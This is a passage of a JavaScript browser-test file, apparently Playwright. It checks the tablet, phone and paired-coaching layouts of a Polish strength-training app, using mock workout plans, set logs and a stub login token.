  if (process.env.SCREENS !== '0') await s.p.screenshot({ path: path.join(SCREENS, `prosty-dyspozycja-${scheme}.png`), fullPage: true });
  await s.p.click('details.rd-more summary'); assert.equal(await s.p.isVisible('#dysp input[data-j="0"]'), true);
  assert.deepEqual(s.p.errors, []);
  await s.ctx.close();
});
test('Podsumowanie: „Coś bolało?” to nagłówek i przycisk „+ Dodaj miejsce”, ból zapisuje się jak dawniej; rozwijane wiersze bez ramki przycisku', async () => {
  const calls = [], { ctx, p } = await page(calls, false, { data: Object.assign({}, DATA, { cfg: Object.assign({}, DATA.cfg, { pain: false }), readiness: [], stan: [{ data: dayRel(-3), miejsce: 'Kolano', strona: 'L', ocena: 2, kontekst: '', cwiczenie: '', notatka: '' }] }) });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  const S = '.sess details.bol > summary';
  assert.equal((await p.innerText(S)).trim(), '+ Dodaj miejsce');
  assert.equal(await p.isVisible('.sess .pl[data-p="kolano"]'), false);
  assert.equal(await p.$eval('.sess details.bol', e => getComputedStyle(e).borderTopWidth), '0px');       // jedna ramka: samego przycisku
  await p.click(S); assert.equal((await p.innerText(S)).trim(), 'Zwiń listę');
  await p.click('.sess .pl[data-p="kolano"]'); await p.click('.prow[data-p="kolano"] .pv[data-v="3"]');
  await p.click('.sess #srpe .pv[data-v="6"]'); await p.click('#saveSess');
  if (await p.isVisible('.s-warn')) await p.click('#saveSess');                                             // niezapisane serie: „Zakończ mimo to”
  assert.match(JSON.stringify((await callsOf(calls, 'logSession', 1))[0]), /kolano:\s*3/);
  // Dyspozycja: wiersz ze strzałką po prawej, bez systemowego trójkąta i bez ramki po bokach
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#nav:not([hidden])'); await p.click('#nav [data-tab="dysp"]');
  for (const d of ['#dysp details.rd-more', '#dysp details.st-old']) {
    await p.waitForSelector(d);
    assert.deepEqual(await p.$eval(d, e => { const c = getComputedStyle(e), s = e.querySelector('summary'); return [c.borderLeftWidth, c.borderTopStyle, getComputedStyle(s).listStyleType, getComputedStyle(s, '::after').borderRightWidth]; }), ['0px', 'solid', 'none', '2px'], d);
  }
  assert.deepEqual(p.errors, []);
  await ctx.close();
});
test('Prowadź na tablecie: lista ćwiczeń obok karty, światła od razu pod serią, przerwa i historia w prawej kolumnie; telefon i klient bez zmian', async () => {
  const day = n => dayRel(n);
  const ex = (order, name, prio, kg, reps, sets = 3) => ({ week: 13, day: 'T1', title: 'Nogi', date: day(0), order, name, prio, sets, reps, pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B2' });
  const log = (w, d, s, kg, rpe) => ({ id: 'ania|' + w + '|T1|1|' + s, tydzien: w, jednostka: 'T1', data: day(d), nr_cw: 1, cwiczenie: 'Przysiad tylny', seria: s, kg, powt: 5, rpe, wykonane: 'TAK', typ: '', zapisano: day(d) + 'T07:00:00.000Z' });
  const LD = { cfg: { name: 'Ania', pain: true, simple: false, extra: 1, swap: 'DOWOLNA', scale: 'RPE', edit: true, own: true, live: true },
    plan: [ex(1, 'Przysiad tylny', 'A', 85, '5', 4), ex(2, 'Rumuński martwy ciąg', 'A', 70, '8'), ex(3, 'Plank', 'K', 'BW', '30 s')],
    logs: [log(13, 0, 1, 85, 8), log(12, -7, 1, 82.5, 8), log(12, -7, 2, 82.5, 9)], sessions: [],
    stan: [{ data: day(0), miejsce: 'Kolano', strona: 'L', ocena: 5, kontekst: 'w ćwiczeniu', cwiczenie: 'Przysiad tylny', notatka: '' }],
    readiness: [{ data: day(0), werdykt: 'Uwaga', powody: 'sen słabszy' }] };
  const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  const JWT = b64({ alg: 'none' }) + '.' + b64({ exp: Math.floor(Date.now() / 1000) + 3600, email: 't@example.com' }) + '.sig';
  for (const scheme of ['light', 'dark']) {
    const calls = []; const { ctx, p } = await page(calls, false, { data: LD, scheme });
    await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); } catch (e) {} }, JWT);
    await p.setViewportSize({ width: 1180, height: 820 });                // iPad Air 11" w poziomie
    await p.goto(base + '?prowadz=ania&j=13%7CT1'); await p.waitForSelector('#tl .tl-i');
    // lewa kolumna: kroki z postępem, bieżący zaznaczony; prawa: historia przysiadu i sygnały klienta z dziś
    assert.equal(await p.locator('#tl .tl-i[data-tl]').count(), 4);       // 3 ćwiczenia + podsumowanie
    assert.match(await p.textContent('#tl .tl-i.on'), /Przysiad tylny.*1\/4/s);
    assert.match(await p.textContent('#tr'), /Przysiad tylny · ostatnio.*82,5 × 5 · 5/s);
    assert.match(await p.textContent('#tr'), /Dyspozycja: Uwaga.*Kolano L 5\/10/s);
    const box = n => p.$eval(n, e => { const r = e.getBoundingClientRect(); return [Math.round(r.left), Math.round(r.right)]; });
    const [tl, card, tr] = [await box('#tl'), await box('.card[data-card="1"]'), await box('#tr')];
    assert.ok(tl[1] < card[0] && card[1] < tr[0], 'trzy kolumny obok siebie: ' + JSON.stringify([tl, card, tr]));
    // światła otwarte pod pierwszą niezapisaną serią: jedno dotknięcie = seria zapisana z RPE 8
    assert.ok(await p.$('.set[data-o="1"][data-s="2"] + .efp.auto'), 'światła pod serią 2');
    await p.click('.set[data-o="1"][data-s="2"] + .efp [data-q="S"]');
    await p.waitForFunction(() => document.querySelector('.set[data-o="1"][data-s="2"]').dataset.st === 'ok');
    const ls = calls.filter(c => c.fn === 'logSet').pop().args[0];
    assert.equal(ls.set, 2); assert.equal(ls.rpe, 8); assert.equal(ls.done, true);
    await p.waitForSelector('.set[data-o="1"][data-s="3"] + .efp.auto');   // od razu następna seria
    assert.equal(await p.locator('.efp').count(), 1);
    // przerwa w prawej kolumnie, nad historią
    await p.waitForSelector('#tr > #rest:not([hidden])');
    assert.match(await p.textContent('#tl .tl-i.on'), /2\/4/);
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `prowadz-tablet-poziom-${scheme}.png`) }); }
    // dotknięcie kroku w lewej kolumnie przenosi do ćwiczenia
    await p.click('#tl [data-tl="1"]');
    await p.waitForFunction(() => document.querySelector('#tl .tl-i.on') && document.querySelector('#tl .tl-i.on').dataset.tl === '1');
    assert.equal(await p.isVisible('.card[data-card="2"]'), true); assert.equal(await p.isVisible('.card[data-card="1"]'), false);
    assert.match(await p.textContent('#tr'), /Rumuński martwy ciąg · ostatnio.*Pierwszy raz/s);
    // pion: pasek ćwiczeń nad kartą, przerwa wraca na dół ekranu
    await p.setViewportSize({ width: 820, height: 1180 });
    await p.waitForFunction(() => document.querySelector('#rest').parentNode === document.body);
    const [sb, cb] = [await p.$eval('#tl', e => e.getBoundingClientRect().bottom), await p.$eval('.card[data-card="2"]', e => e.getBoundingClientRect().top)];
    assert.ok(sb < cb, 'pasek ćwiczeń nad kartą: ' + sb + ' / ' + cb);
    if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, `prowadz-tablet-pion-${scheme}.png`) });
    // telefon: bez kolumn
    await p.setViewportSize({ width: 390, height: 844 });
    await p.waitForFunction(() => !document.querySelector('#tl') && !document.body.classList.contains('tl'));
    assert.ok(await p.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth + 1), 'bez przewijania w bok na telefonie');
    // inna zakładka: kolumny znikają
    await p.setViewportSize({ width: 1180, height: 820 }); await p.waitForSelector('#tl');
    await p.click('#nav [data-tab="plan"]'); await p.waitForFunction(() => !document.querySelector('#tl'));
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
  // klient na tablecie: domyślnie tryb skupienia z kolumnami (1.12); wybrana „Cała lista” = bez kolumn (układ tabletu tylko w trybie skupienia)
  const { ctx, p } = await page([], false, { data: Object.assign({}, LD, { cfg: Object.assign({}, LD.cfg, { live: false }) }) });
  await p.setViewportSize({ width: 1180, height: 820 });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#tl .tl-i');
  await p.evaluate(() => localStorage.setItem('fx_kabc', '0')); await p.reload(); await p.waitForSelector('.set[data-o="1"]', { state: 'attached' });
  assert.equal(await p.$('#tl'), null);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});
// tryb skupienia (domyślny od 768 px): karta „Trener skomentował” widoczna na kroku, na którym klient wszedł, i na pierwszym kroku (jak „Od trenera"),
// schowana po przejściu dalej; wcześniej fxDraw chowała ją zawsze, więc klient z iPada widział nowe komentarze tylko na ekranie „Dziś” i jako kropkę w menu
test('iPad klienta: nowe komentarze trenera w trybie skupienia', async () => {
  const day = n => { const x = new Date(); x.setDate(x.getDate() + n); return x.toISOString().slice(0, 10); };
  const ex = (order, name, prio, kg, reps, sets = 3) => ({ week: 13, day: 'T1', title: 'Nogi', date: day(0), order, name, prio, sets, reps, pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B2' });
  const D = { cfg: { name: 'Ania', pain: true, simple: false, extra: 1, swap: 'DOWOLNA', scale: 'RPE', edit: true, own: true },
    plan: [ex(1, 'Przysiad tylny', 'A', 85, '5', 2), ex(2, 'Rumuński martwy ciąg', 'A', 70, '8'), ex(3, 'Plank', 'K', 'BW', '30 s')],
    logs: [1, 2].map(s => ({ id: 'ania|13|T1|1|' + s, tydzien: 13, jednostka: 'T1', data: day(0), nr_cw: 1, cwiczenie: 'Przysiad tylny', seria: s, kg: 85, powt: 5, rpe: 8, wykonane: 'TAK', typ: '',
      zapisano: day(0) + 'T07:00:00.000Z', komentarz_trenera: s === 1 ? 'Kolana na zewnątrz w dole, reszta bardzo dobrze.' : '' })), sessions: [] };
  for (const scheme of ['light', 'dark']) {
    const { ctx, p } = await page([], false, { data: D, scheme, touch: true });
    await p.setViewportSize({ width: 820, height: 1180 });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('#tl .tl-i');
    const vis = () => p.$eval('#main > .cnote', e => !e.classList.contains('fx-off') && e.offsetParent !== null).catch(() => false);
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `ipad-komentarze-skupienie-${scheme}.png`) }); }
    assert.match(await p.textContent('#fx-title'), /Ćwiczenie 2 z 3/);               // wejście: pierwszy niezrobiony krok
    assert.ok(await vis(), 'krok, na którym klient wszedł: karta z komentarzem');
    // od 5.12 (kajet): w trakcie treningu jedna linia „Trener skomentował”, treść po dotknięciu
    assert.match(await p.textContent('#main > .cnote'), /Trener skomentował/);
    await p.click('#cn-open'); assert.match(await p.textContent('#main > .cnote'), /Kolana na zewnątrz/);
    if (scheme === 'light') {
      await p.evaluate(() => fxGo(2)); assert.equal(await vis(), false, 'klient przeszedł dalej: karta schowana');
      await p.evaluate(() => fxGo(0)); assert.ok(await vis(), 'pierwszy krok: karta wraca (jak „Od trenera”)');
      await p.click('#cn-ok'); assert.equal(await p.$('#main > .cnote'), null);
    }
    assert.deepEqual(await a11y(p), []);
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});
test('iPad klienta (1.12, PR 6 przeglądu): tryb skupienia domyślnie, zrobiony krok z ✓, dwie kolumny kart od 1024 px, telefon bez zmian', async () => {
  const day = n => dayRel(n);
  const ex = (order, name, prio, kg, reps, sets = 3) => ({ week: 13, day: 'T1', title: 'Nogi', date: day(0), order, name, prio, sets, reps, pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B2' });
  const D = { cfg: { name: 'Ania', pain: true, simple: false, extra: 1, swap: 'DOWOLNA', scale: 'RPE', edit: true, own: true },
    plan: [ex(1, 'Przysiad tylny', 'A', 85, '5', 2), ex(2, 'Rumuński martwy ciąg', 'A', 70, '8'), ex(3, 'Plank', 'K', 'BW', '30 s')],
    logs: [1, 2].map(s => ({ id: 'ania|13|T1|1|' + s, tydzien: 13, jednostka: 'T1', data: day(0), nr_cw: 1, cwiczenie: 'Przysiad tylny', seria: s, kg: 85, powt: 5, rpe: 8, wykonane: 'TAK', typ: '', zapisano: day(0) + 'T07:00:00.000Z' })), sessions: [] };
  for (const scheme of ['light', 'dark']) {
    const { ctx, p } = await page([], false, { data: D, scheme, touch: true });
    await p.setViewportSize({ width: 1180, height: 820 });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('#tl .tl-i');                 // bez wyboru klienta: od razu tryb skupienia
    const done = await p.$eval('#tl [data-tl="0"]', b => ({ cls: [...b.classList], i: b.querySelector('i').textContent, h: Math.round(b.getBoundingClientRect().height), em: b.querySelector('em').textContent }));
    assert.ok(done.cls.includes('dn') && !done.cls.includes('ok'), 'zrobiony krok = .dn (nie .ok, czyli nie przycisk ✓ serii)');
    assert.equal(done.i, '✓'); assert.equal(done.em, '2/2'); assert.ok(done.h < 100, 'zrobiony krok bez obrysu i wysokości przycisku ✓');
    assert.match(await p.textContent('#tl .tl-i.on'), /Rumuński martwy ciąg/);
    assert.deepEqual(await a11y(p), []);
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `ipad-klient-skupienie-${scheme}.png`) }); }
    // Plan, Trener i Postęp: dwie kolumny kart; Dyspozycja: pomiary po lewej, ból i historia po prawej
    await p.click('#nav [data-tab="plan"]'); assert.equal(await p.$eval('#plan', m => getComputedStyle(m).columnCount), '2');
    await p.click('#nav [data-tab="dysp"]');
    const [l, r] = await p.$$eval('#dysp > .rd-col', c => c.map(x => Math.round(x.getBoundingClientRect().left)));
    assert.ok(l < r, 'Dyspozycja w dwóch kolumnach');
    assert.ok(await p.$('#dysp > .rd-col:first-child, #dysp > .rd-col #rd-save'), 'Zapisz w kolumnie z pomiarami');
    await p.click('#nav [data-tab="postep"]'); await p.click('[data-pt="tyd"]');
    assert.equal(await p.$eval('#postep', m => getComputedStyle(m).columnCount), '2');
    await p.click('[data-pt="pulpit"]'); assert.equal(await p.$eval('#postep', m => getComputedStyle(m).columnCount), 'auto');   // Pulpit ma własną siatkę
    assert.ok(await p.evaluate(() => document.documentElement.scrollWidth <= innerWidth + 1), 'bez przewijania w bok');
    // telefon: jedna kolumna, lista ćwiczeń jak dotąd
    await p.setViewportSize({ width: 390, height: 844 });
    await p.click('#nav [data-tab="plan"]'); assert.equal(await p.$eval('#plan', m => getComputedStyle(m).columnCount), 'auto');
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
  const { ctx, p } = await page([], false, { data: D });                                   // telefon bez wyboru: lista
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="2"]');
  assert.equal(await p.$('#fx'), null);
  await ctx.close();
});

test('Postęp na tablecie w poziomie: Pulpit (kafle, siła, kalendarz, tonaż, wykonanie) domyślnie; telefon bez Pulpitu', async () => {
  // stała data w środku miesiąca: Pulpit pokazuje tylko bieżący miesiąc, a dzień sprzed 7 dni w dniach 1–7 leżałby w poprzednim
  const NOW = new Date('2026-11-19T12:00:00');
  const day = n => dayRel(n, NOW);
  const ex = (w, d, order, name, prio, kg) => ({ week: w, day: 'T1', title: 'Nogi', date: day(d), order, name, prio, sets: 3, reps: '5', pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B2' });
  const plan = [], logs = [], sessions = [];
  [[10, -21, 77.5], [11, -14, 80], [12, -7, 82.5]].forEach(([w, d, kg]) => {
    plan.push(ex(w, d, 1, 'Przysiad tylny', 'A', kg));
    for (let s = 1; s <= 3; s++) logs.push({ id: 'kabc|' + w + '|T1|1|' + s, tydzien: w, jednostka: 'T1', data: day(d), nr_cw: 1, cwiczenie: 'Przysiad tylny', seria: s, kg, powt: 5, rpe: 8, wykonane: 'TAK', typ: '', zapisano: day(d) + 'T07:00:00.000Z' });
    sessions.push({ id: 'kabc|' + w + '|T1', tydzien: w, jednostka: 'T1', data: day(d), start: day(d) + 'T07:00:00.000Z', koniec: day(d) + 'T08:00:00.000Z', czas_min: 60, rpe_sesji: 7, samopoczucie: 4 });
  });
  plan.push(ex(13, 0, 1, 'Przysiad tylny', 'A', 85));
  const D = { cfg: { name: 'Ola', pain: true, simple: false, extra: 1 }, plan, logs, sessions, readiness: [], stan: [] };
  for (const scheme of ['light', 'dark']) {
    const { ctx, p } = await page([], false, { data: D, scheme });
    await p.clock.install({ time: NOW });
    await p.setViewportSize({ width: 1180, height: 820 });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set', { state: 'attached' });
    await p.click('#nav [data-tab="postep"]'); await p.waitForSelector('#postep .pd-k');
    assert.equal(await p.getAttribute('#postep [data-pt="pulpit"]', 'aria-selected'), 'true');
    assert.match(await p.textContent('#postep .pd-k'), /Passa.*Ten tydzień.*Szac\. maks\..*Przysiad tylny.*Tonaż tygodnia/s);
    assert.ok(await p.$('#postep .pd-g .pd2 #p-ex'), 'Siła z wyborem ćwiczenia');
    assert.ok(await p.$('#postep .pd-g .mo-g'), 'kalendarz miesiąca');
    assert.match(await p.textContent('#postep .pd-g'), /Tonaż tygodniowy.*W tym tygodniu jeszcze nic/s);
    const [a, b] = [await p.$eval('#postep .pd-g .pd2', e => e.getBoundingClientRect().right), await p.$eval('#postep .pd-g .mo-g', e => e.getBoundingClientRect().left)];
    assert.ok(a < b, 'Siła i kalendarz obok siebie');
    // dzień w kalendarzu: lista treningów zostaje na Pulpicie
    await p.click(`#postep [data-md="${day(-7)}"]`); await p.waitForSelector('#postep .pd-g [data-mu]');
    assert.equal(await p.getAttribute('#postep [data-pt="pulpit"]', 'aria-selected'), 'true');
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `klient-pulpit-${scheme}.png`), fullPage: true }); }
    await p.click('#postep [data-pt="tyd"]'); await p.waitForFunction(() => !document.querySelector('#postep .pd-k'));
    // telefon: bez Pulpitu, zakładka Tydzień
    await p.setViewportSize({ width: 390, height: 844 });
    await p.waitForFunction(() => !document.querySelector('#postep [data-pt="pulpit"]'));
    assert.equal(await p.getAttribute('#postep [data-pt="tyd"]', 'aria-selected'), 'true');
    assert.ok(await p.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth + 1), 'bez przewijania w bok');
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});
test('Klient na tablecie w trybie skupienia: trzy kolumny, wykres siły, „Od trenera”, postęp jednostki; bez sygnałów dla trenera', async () => {
  const day = n => dayRel(n);
  const ex = (order, name, prio, kg, reps, sets = 3) => ({ week: 13, day: 'T1', title: 'Nogi', date: day(0), order, name, prio, sets, reps, pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B2', infos: order === 1 ? [{ n: 'Przysiad', u: 'https://example.com/film' }] : [] });
  const log = (w, d, s, kg, x) => Object.assign({ id: 'kabc|' + w + '|T1|1|' + s, tydzien: w, jednostka: 'T1', data: day(d), nr_cw: 1, cwiczenie: 'Przysiad tylny', seria: s, kg, powt: 5, rpe: 8, wykonane: 'TAK', typ: '', zapisano: day(d) + 'T07:00:00.000Z' }, x || {});
  const D = { cfg: { name: 'Ola', pain: true, simple: false, extra: 1 },
    plan: [ex(1, 'Przysiad tylny', 'A', 85, '5', 4), ex(2, 'Rumuński martwy ciąg', 'B', 70, '8')],
    logs: [log(13, 0, 1, 85), log(12, -7, 1, 82.5, { komentarz_trenera: 'Kolana na zewnątrz.' }), log(11, -14, 1, 80), log(10, -21, 1, 77.5)], sessions: [],
    stan: [{ data: day(0), miejsce: 'Kolano', strona: 'L', ocena: 5, kontekst: 'w ćwiczeniu', cwiczenie: 'Przysiad tylny', notatka: '' }],
    readiness: [{ data: day(0), werdykt: 'Uwaga', powody: 'sen słabszy' }] };
  for (const scheme of ['light', 'dark']) {
    const calls = []; const { ctx, p } = await page(calls, false, { data: D, scheme });
    await ctx.addInitScript(() => { try { localStorage.setItem('fx_kabc', '1'); } catch (e) {} });
    await p.setViewportSize({ width: 1180, height: 820 });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('#tl .tl-i');
    assert.equal(await p.evaluate(() => document.body.classList.contains('tl')), true);
    // lewa: postęp jednostki; prawa: wykres siły (3 wcześniejsze treningi), historia, uwaga trenera, „Jak wykonać”
    assert.match(await p.textContent('#tl .tl-day'), /Dziś · 1 z 7 serii.*następne: Przysiad tylny/s);
    assert.match(await p.textContent('#tr .tr-ch'), /Siła · 3 treningi.*▲ \+6 kg od/s);
    assert.ok(await p.$('#tr .tr-ch svg'), 'wykres');
    assert.equal(await p.isVisible('#main > .fx'), false, 'bez paska „Ćwiczenie n z m” (lista po lewej)');
    assert.ok(await p.evaluate(() => { const c = document.querySelector('.card.fxc'); return c.querySelector('.ch').getBoundingClientRect().bottom <= c.querySelector('.rx').getBoundingClientRect().top + 1; }), 'nazwa ćwiczenia nie zasłania recepty (--stick po zmianie układu)');
    assert.match(await p.textContent('#tr'), /Od trenera.*Kolana na zewnątrz\..*do serii 1/s);
    assert.doesNotMatch(await p.textContent('#tr'), /Od klienta|Dyspozycja: Uwaga/);   // sygnały tylko dla trenera w „Prowadź”
    assert.equal(await p.getAttribute('.card[data-card="1"] a.infb', 'href'), 'https://example.com/film');
    // jeden film = ten sam link co ▶ w karcie (a.click() z przycisku nie otwiera nowej karty na iPadzie)
    assert.equal(await p.getAttribute('#tr a#tr-how', 'href'), 'https://example.com/film', '„Jak wykonać” w prawej kolumnie');
    assert.equal(await p.getAttribute('#tr a#tr-how', 'target'), '_blank');
    // światła od razu pod serią, zapis jak w „Prowadź”
    await p.click('.set[data-o="1"][data-s="2"] + .efp [data-q="S"]');
    await p.waitForFunction(() => document.querySelector('.set[data-o="1"][data-s="2"]').dataset.st === 'ok');
    assert.equal(calls.filter(c => c.fn === 'logSet').pop().args[0].rpe, 8);
    await p.waitForFunction(() => /2 z 7/.test(document.querySelector('#tl .tl-day').textContent));
    // w przerwie pasek „‹ · Następne” da się przewinąć cały nad dolne menu (1.12: był pod menu i strona odbijała w dół)
    await p.waitForFunction(() => document.body.classList.contains('resting'));
    await p.evaluate(() => window.scrollTo(0, 1e6));
    assert.ok(await p.evaluate(() => document.querySelector('#fx-nav').getBoundingClientRect().bottom <= document.querySelector('#nav').getBoundingClientRect().top), 'pasek kroków nad dolnym menu w przerwie');
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `klient-tablet-poziom-${scheme}.png`) }); }
    // pion: pasek ćwiczeń u góry, bez karty postępu
    await p.setViewportSize({ width: 820, height: 1180 });
    await p.waitForFunction(() => document.querySelector('#rest').parentNode === document.body);
    assert.equal(await p.isVisible('#tl .tl-day'), false);
    // bez paska „Ćwiczenie n z m” (lista kroków go zastępuje); „☰ Cała lista” pierwszym kafelkiem listy (komentarz Damiana 1.12)
    assert.equal(await p.isVisible('#main > .fx'), false);
    const [ta, t1] = await p.evaluate(() => [document.querySelector('#tl-all'), document.querySelector('#tl .tl-i')].map(e => e.getBoundingClientRect().x));
    assert.ok(ta < t1, '„Cała lista” przed ćwiczeniami');
    if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, `klient-tablet-pion-${scheme}.png`) });
    await p.setViewportSize({ width: 390, height: 844 });
    await p.waitForFunction(() => !document.querySelector('#tl') && !document.body.classList.contains('tl'));
    assert.equal(await p.isVisible('#main > .fx'), true, 'telefon: pasek „Ćwiczenie n z m” zostaje');
    // tablet: „☰ Cała lista” z listy kroków wyłącza tryb skupienia
    await p.setViewportSize({ width: 1180, height: 820 }); await p.waitForSelector('#tl-all');
    assert.equal(await p.isVisible('#main > .fx'), false);
    await p.click('#tl-all'); await p.waitForFunction(() => !document.querySelector('#tl'));
    assert.equal(await p.evaluate(() => localStorage.getItem('fx_kabc')), '0');
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});

test('Prowadź parę: dwie zakładki z osobnymi ramkami, przerwa klienta w tle widoczna na pasku, koniec przerwy miga i „Przełącz”; zamykanie i druga osoba z listy', async () => {
  const day = n => dayRel(n);
  const ex = (order, name, prio, kg, reps, sets = 3) => ({ week: 13, day: 'T1', title: 'Nogi', date: day(0), order, name, prio, sets, reps, pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B2' });
  const D = name => ({ cfg: { name, pain: true, simple: false, extra: 1, swap: 'DOWOLNA', scale: 'RPE', edit: true, own: true, live: true },
    plan: name === 'Ania' ? [ex(1, 'Przysiad tylny', 'A', 85, '5', 4), ex(2, 'Plank', 'K', 'BW', '30 s')] : [ex(1, 'Wyciskanie leżąc', 'A', 60, '6'), ex(2, 'Wiosłowanie', 'B', 40, '10')],
    logs: [], sessions: [] });
  const NAMES = { ania: 'Ania', bartek: 'Bartek', cela: 'Cela' };
  const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  const JWT = b64({ alg: 'none' }) + '.' + b64({ exp: Math.floor(Date.now() / 1000) + 3600, email: 't@example.com' }) + '.sig';
  for (const scheme of ['light', 'dark']) {
    const calls = [];
    const { ctx, p } = await page(calls, false, { scheme, data: b => D(NAMES[b.as] || 'Ania'),
      api: b => b.fn === 'trKlienci' ? [{ id: 'ania', name: 'Ania', on: true }, { id: 'cela', name: 'Cela', on: true, link: 'https://x/?k=ksecret' }, { id: 'dawid', name: 'Dawid', on: false }] : null });
    await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); } catch (e) {} }, JWT);
    await p.setViewportSize({ width: 1180, height: 820 });
    await p.goto(base + 'para.html?a=ania&b=bartek&ja=13%7CT1&d=bartek');
    await p.waitForFunction(() => /Ania/.test(document.querySelector('.pt[data-i="0"]').textContent) && /Bartek/.test(document.querySelector('.pt[data-i="1"]').textContent));
    const fa = p.frame({ url: /prowadz=ania/ }), fb = p.frame({ url: /prowadz=bartek/ });
    assert.ok(fa && fb, 'dwie ramki');
    await fa.waitForSelector('.set[data-o="1"]'); await fb.waitForSelector('.set[data-o="1"]');
    assert.equal(await fa.evaluate(() => getComputedStyle(document.querySelector('#live-back')).display), 'none');   // wyjście jest na pasku pary
    // domyślnie w poziomie obok siebie: obie ramki widoczne, każda w połowie ekranu (układ jak na telefonie)
    assert.deepEqual(await p.$$eval('#pf iframe', f => f.map(x => [x.className, Math.round(x.getBoundingClientRect().left), Math.round(x.getBoundingClientRect().width)])), [['', 0, 590], ['', 590, 590]]);
    // obok siebie: bez zakładek, imię w nagłówku ramki, jedna linia; RPE / RIR raz na pasku
    assert.equal(await p.isVisible('.pt'), false);
    await fa.waitForFunction(() => document.body.classList.contains('pside') && /^Ania$/.test(document.querySelector('#eyebrow').textContent));
    assert.ok(await fa.evaluate(() => document.querySelector('header').getBoundingClientRect().height < 64));
    assert.equal(await fa.isVisible('header .sc'), false); assert.equal(await p.locator('.psc [data-sc]').count(), 2);
    assert.equal(await fa.evaluate(() => document.body.classList.contains('tl')), false);
    // obok siebie bez dolnego menu: Plan i Postęp w „⋯” ramki, z Planu menu wraca na Trening
    assert.equal(await fa.isVisible('#nav'), false);
    await fa.click('#umore'); await fa.click('#u-plan');
    assert.equal(await fa.isVisible('#plan'), true); assert.equal(await fa.isVisible('#nav'), true);
    await fa.click('#nav [data-tab="trening"]'); assert.equal(await fa.isVisible('#nav'), false);
    await fa.waitForSelector('.set[data-o="1"][data-s="1"] + .efp.auto'); await fb.waitForSelector('.set[data-o="1"][data-s="1"] + .efp.auto');   // światła od razu, też w połowie ekranu
    await fb.waitForSelector('.set[data-o="1"]');
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `prowadz-para-obok-${scheme}.png`) }); }
    assert.equal(await p.isVisible('#p-side'), false, 'opcje schowane pod pływającym ⋯');
    assert.deepEqual(await p.$eval('#p-fab', b => { const r = b.getBoundingClientRect(); return [Math.round(r.left + r.width / 2), Math.round(r.top + r.height / 2)]; }), [590, 28]);    // na kresce między osobami, w pasku nagłówków (U11)
    await p.click('#p-fab'); assert.equal(await p.isVisible('.psc [data-sc="RIR"]'), true);
    if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, `prowadz-para-obok-opcje-${scheme}.png`) });
    await p.click('#p-fab'); assert.equal(await p.isVisible('#p-side'), false);   // drugi raz zwija
    await p.click('#p-fab');
    await p.click('#p-side');                                               // przełącznik na zakładki (zapamiętany)
    assert.equal(await p.evaluate(() => localStorage.getItem('para_obok')), '0');
    assert.equal(await p.getAttribute('#pf iframe:nth-child(2)', 'class'), 'off');
    await fa.waitForSelector('#tl .tl-i');
    // seria Ani → przerwa z zegarem na jej zakładce, zapis jako Ania
    await fa.click('.set[data-o="1"][data-s="1"] + .efp [data-q="S"]');
    await p.waitForSelector('.pt[data-i="0"].rest .clk');
    assert.match(await p.textContent('.pt[data-i="0"]'), /przerwa · Przysiad tylny\s*[12]:\d\d/);
    assert.equal(calls.filter(c => c.fn === 'logSet').pop().as, 'ania');
    // przełączenie na Bartka: jego ramka widoczna, Ani w tle z działającym zegarem
    await p.click('.pt[data-i="1"]');
    assert.equal(await p.getAttribute('#pf iframe:nth-child(1)', 'class'), 'off');
    assert.equal(await p.isVisible('#pban'), false);
    await fb.click('.set[data-o="1"][data-s="1"] + .efp [data-q="L"]');
    await p.waitForFunction(() => /1\/4 serii|1\/3 serii/.test(document.querySelector('.pt[data-i="1"]').textContent) || document.querySelector('.pt[data-i="1"].rest'));
    assert.equal(calls.filter(c => c.fn === 'logSet').pop().as, 'bartek');
    // koniec przerwy Ani, gdy na ekranie jest Bartek: zakładka miga, dymek „Przełącz”
    await fa.evaluate(() => { REST.end = Date.now() - 1; restTick(); });
    await p.waitForSelector('.pt[data-i="0"].due');
    assert.match(await p.textContent('#pban'), /Ania · koniec przerwy/);
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `prowadz-para-${scheme}.png`) }); }
